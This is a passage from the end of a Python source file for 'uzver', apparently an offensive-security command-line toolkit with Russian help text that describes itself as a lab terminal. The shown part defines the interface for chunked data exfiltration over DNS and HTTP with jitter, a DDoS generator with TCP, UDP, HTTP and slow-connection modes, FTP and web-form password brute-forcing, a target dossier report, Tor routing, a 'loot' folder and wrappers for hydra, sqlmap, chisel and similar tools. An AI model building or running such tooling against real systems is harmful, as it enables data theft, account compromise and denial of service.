    cd = cs.add_parser("dec", parents=[common])
    cd.add_argument("file")
    cd.add_argument("-p", "--password")
    cd.add_argument("-o", "--out")
    cd.set_defaults(func=cmd_crypto_dec)

    ch2 = cs.add_parser("hash", parents=[common])
    ch2.add_argument("file")
    ch2.add_argument("--algo", default="sha256")
    ch2.set_defaults(func=cmd_crypto_hash)

    csg = cs.add_parser("sign", parents=[common])
    csg.add_argument("file")
    csg.add_argument("-p", "--password")
    csg.set_defaults(func=cmd_crypto_sign)

    cst = cs.add_parser("stego", parents=[common])
    cst.add_argument("action", choices=["hide", "take"])
    cst.add_argument("carrier")
    cst.add_argument("payload", nargs="?")
    cst.add_argument("-o", "--out", required=True)
    cst.set_defaults(func=cmd_crypto_stego)

    ex = sub.add_parser("exfil", parents=[common], help="вынос данных чанками")
    es = ex.add_subparsers(dest="sub", required=True)

    ed = es.add_parser("dns", parents=[common])
    ed.add_argument("file")
    ed.add_argument("--zone", required=True)
    ed.add_argument("--label", type=int, default=48)
    ed.add_argument("-p", "--password")
    ed.add_argument("--send", action="store_true")
    ed.add_argument("--server")
    ed.add_argument("--jitter", type=float, default=0.05)
    ed.add_argument("--timeout", type=float, default=3)
    ed.set_defaults(func=cmd_exfil_dns)

    eh = es.add_parser("http", parents=[common])
    eh.add_argument("file")
    eh.add_argument("--url", required=True)
    eh.add_argument("--chunk", type=int, default=65536)
    eh.add_argument("--jitter", type=float, default=0.3)
    eh.add_argument("-p", "--password")
    eh.add_argument("--timeout", type=float, default=15)
    eh.set_defaults(func=cmd_exfil_http)

    dd = sub.add_parser("ddos", parents=[common], help="генератор нагрузки")
    dd.add_argument("mode", choices=["tcp", "udp", "http", "slow"])
    dd.add_argument("--target", required=True)
    dd.add_argument("--port", type=int, default=80)
    dd.add_argument("--duration", type=int, default=20)
    dd.add_argument("--conns", type=int, default=50)
    dd.add_argument("--rate", type=float, default=0,
                   help="операций в секунду на воркер, 0 = без паузы")
    dd.add_argument("--size", type=int, default=1024,
                   help="размер UDP-полезной нагрузки")
    dd.add_argument("--scheme", default="http", choices=["http", "https"])
    dd.set_defaults(func=cmd_ddos)

    br = sub.add_parser("brute", parents=[common], help="простой брут")
    br.add_argument("proto", choices=["ftp", "http", "http-form"])
    br.add_argument("host", nargs="?", help="хост для ftp")
    br.add_argument("--port", type=int, default=21)
    br.add_argument("--url", help="адрес для http / http-form")
    br.add_argument("--users", help="admin,root или @словарь.txt")
    br.add_argument("--passwords", help="pass,123 или @словарь.txt")
    br.add_argument("--user-field", default="username")
    br.add_argument("--pass-field", default="password")
    br.add_argument("--fail", default="",
                   help="подстрока в ответе при неверном пароле")
    br.add_argument("--delay", type=float, default=0.1)
    br.add_argument("--timeout", type=float, default=6)
    br.add_argument("--stop", action="store_true", help="стоп после первой находки")
    br.set_defaults(func=cmd_brute)

    wip = sub.add_parser("wipe", parents=[common], help="затереть файл насмерть")
    wip.add_argument("file")
    wip.add_argument("--passes", type=int, default=3)
    wip.set_defaults(func=cmd_wipe)

    hu = sub.add_parser("hunt", parents=[common],
                        help="разведка+скан+веб → отчёт одним прогоном")
    hu.add_argument("target")
    hu.add_argument("-p", "--ports")
    hu.add_argument("--server", help="DNS-сервер")
    hu.add_argument("--timeout", type=float, default=2.0)
    hu.add_argument("--conns", type=int, default=200)
    hu.set_defaults(func=cmd_hunt)

    rp = sub.add_parser("report", parents=[common], help="досье цели в markdown")
    rp.add_argument("target")
    rp.add_argument("--server", help="DNS-сервер")
    rp.add_argument("--timeout", type=float, default=8)
    rp.set_defaults(func=cmd_report)

    ins = sub.add_parser("install", parents=[common],
                         help="установить команду uzver (лаунчер в PATH)")
    ins.add_argument("--bin", help="папка для лаунчера, по умолчанию ~/.local/bin")
    ins.set_defaults(func=cmd_install)

    hy = sub.add_parser("hydra", parents=[common], help="проверить Hydra и показать справку")
    hy.set_defaults(func=cmd_hydra_info)

    netp = sub.add_parser("net", parents=[common], help="сетевые диагностические утилиты")
    nets = netp.add_subparsers(dest="sub", required=True)
    hp = nets.add_parser("hping", parents=[common], help="ограниченные ICMP echo запросы")
    hp.add_argument("host")
    hp.add_argument("-c", "--count", type=int, default=3)
    hp.set_defaults(func=cmd_hping_echo)

    jp = cs.add_parser("john-show", parents=[common], help="показать результаты из локального hash-файла")
    jp.add_argument("hashfile")
    jp.add_argument("--format")
    jp.set_defaults(func=cmd_john_show)

    cp = sub.add_parser("chisel-info", parents=[common], help="версия Chisel")
    cp.set_defaults(func=cmd_chisel_info)

    th = sub.add_parser("tool-help", parents=[common], help="справка внешней утилиты")
    th.add_argument("tool", choices=["hping3", "nmap", "masscan", "sqlmap", "hydra", "john", "patator", "ffuf", "nuclei", "subfinder", "chisel", "httpx", "katana", "gau", "hey", "proxychains4", "tor"])
    th.set_defaults(func=cmd_tool_help)

    return p

def run_cli(argv):
    global USE_TOR
    a = build_parser().parse_args(argv)
    if getattr(a, "tor", False):
        USE_TOR = True
    return a.func(a)

class Shell(cmd.Cmd):
    intro = (f"uzver {VERSION} — лабораторный терминал. "
             f"'help' для списка, 'exit' для выхода.")
    prompt = "uzver> "

    def __init__(self):
        super().__init__()
        self.ctx = {"target": None, "lhost": None, "lport": None}

    def _expand(self, tok):
        for k, v in self.ctx.items():
            if v:
                tok = tok.replace("{" + k + "}", str(v))
        return tok

    def emptyline(self):
        return False

    def do_help(self, arg):
        print(EPILOG)

    def do_use(self, arg):
        self.ctx["target"] = arg.strip() or None
        ok(f"цель: {self.ctx['target']}")

    def do_set(self, arg):
        parts = arg.split()
        if len(parts) < 2:
            warn("set <ключ> <значение>")
            return
        self.ctx[parts[0]] = " ".join(parts[1:])

    def do_ctx(self, arg):
        print(json.dumps(self.ctx, ensure_ascii=False, indent=2))

    def do_tor(self, arg):
        arg = (arg or "").strip()
        first, _, rest = arg.partition(" ")
        if first in ("on", "off", "status", "check", "ip"):
            run_cli(["tor", first])
        elif first == "wrap" and rest:
            try:
                run_cli(["tor", "wrap"] + shlex.split(rest))
            except ValueError as e:
                err(f"разбор строки: {e}")
        else:
            warn("tor on|off|status|check|ip|wrap <команда>")

    def do_loot(self, arg):
        LOOT.mkdir(parents=True, exist_ok=True)
        for f in sorted(LOOT.iterdir()):
            print(f"  {f.stat().st_size:>10}  {f.name}")

    def do_exit(self, arg):
        return True

    do_quit = do_exit

    def default(self, line):
        line = line.strip()
        if not line:
            return False
        if line.startswith("!"):
            os.system(line[1:])
            return False
        try:
            argv = [self._expand(t) for t in shlex.split(line)]
        except ValueError as e:
            err(f"разбор строки: {e}")
            return False
        try:
            run_cli(argv)
        except SystemExit:
            pass
        except Exception as e:
            err(f"{type(e).__name__}: {e}")
        return False

def main(argv=None):
    argv = list(sys.argv[1:] if argv is None else argv)
    ROOT.mkdir(parents=True, exist_ok=True)
    LOOT.mkdir(parents=True, exist_ok=True)
    if not argv:
        try:
            Shell().cmdloop()
        except KeyboardInterrupt:
            print()
        return 0
    try:
        rc = run_cli(argv)
    except KeyboardInterrupt:
        warn("прервано")
        return 130
    return rc if isinstance(rc, int) else 0

if __name__ == "__main__":
    sys.exit(main())
